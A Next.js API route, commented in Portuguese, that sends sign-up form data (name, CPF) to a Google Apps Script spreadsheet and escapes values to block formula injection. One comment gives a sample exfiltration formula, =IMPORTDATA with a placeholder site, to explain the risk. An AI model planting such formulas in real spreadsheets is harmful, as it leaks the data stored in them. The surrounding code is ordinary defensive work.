import { NextRequest, NextResponse } from "next/server";
import { steps } from "@/components/cadastro/data/questions";

// Repassa o cadastro para o Google Apps Script (que grava na planilha).
// Feito no servidor: evita CORS e não expõe a URL do script no navegador.
const SCRIPT_URL = process.env.GOOGLE_SCRIPT_URL;

// Só os campos do formulário são repassados
const CAMPOS = steps.flatMap((s) => s.fields.map((f) => f.id));
const TAMANHO_MAX = 300;
const TIMEOUT_MS = 25_000;

// Apps Script frio + LockService podem passar dos 10s padrão da Vercel
export const maxDuration = 30;

// appendRow interpreta texto iniciado por = + - @ como fórmula (ex.: =IMPORTDATA("site?"&A1)
// vazaria dados da planilha). O apóstrofo força o Sheets a gravar como texto puro.
function textoSeguro(valor: string): string {
  return /^[=+\-@]/.test(valor) ? `'${valor}` : valor;
}

export async function POST(req: NextRequest) {
  if (!SCRIPT_URL) {
    return NextResponse.json({ success: false, error: "GOOGLE_SCRIPT_URL não configurada" }, { status: 500 });
  }

  let bruto: unknown;
  try {
    bruto = await req.json();
  } catch {
    return NextResponse.json({ success: false, error: "JSON inválido" }, { status: 400 });
  }
  if (!bruto || typeof bruto !== "object") {
    return NextResponse.json({ success: false, error: "Dados inválidos" }, { status: 400 });
  }

  const entrada = bruto as Record<string, unknown>;
  const dados: Record<string, string> = {};
  for (const campo of CAMPOS) {
    const valor = entrada[campo];
    if (typeof valor === "string") dados[campo] = textoSeguro(valor.trim().slice(0, TAMANHO_MAX));
  }

  if (!dados.nome || !dados.cpf) {
    return NextResponse.json({ success: false, error: "Nome e CPF são obrigatórios" }, { status: 400 });
  }

  try {
    // O Apps Script responde com redirect (302) para o JSON final; o fetch segue sozinho
    const resp = await fetch(SCRIPT_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(dados),
      cache: "no-store",
      signal: AbortSignal.timeout(TIMEOUT_MS),
    });

    const texto = await resp.text();
    let resultado: { success?: boolean; error?: string };
    try {
      resultado = JSON.parse(texto);
    } catch {
      console.error("Resposta inesperada do Apps Script:", resp.status, texto.slice(0, 500));
      return NextResponse.json({ success: false, error: "Resposta inválida da planilha" }, { status: 502 });
    }

    if (!resultado.success) {
      console.error("Apps Script retornou erro:", resultado.error);
      return NextResponse.json({ success: false, error: "Não foi possível salvar na planilha" }, { status: 502 });
    }

    return NextResponse.json({ success: true });
  } catch (err) {
    console.error("Erro ao chamar o Apps Script:", err);
    return NextResponse.json({ success: false, error: "Falha de conexão com a planilha" }, { status: 502 });
  }
}
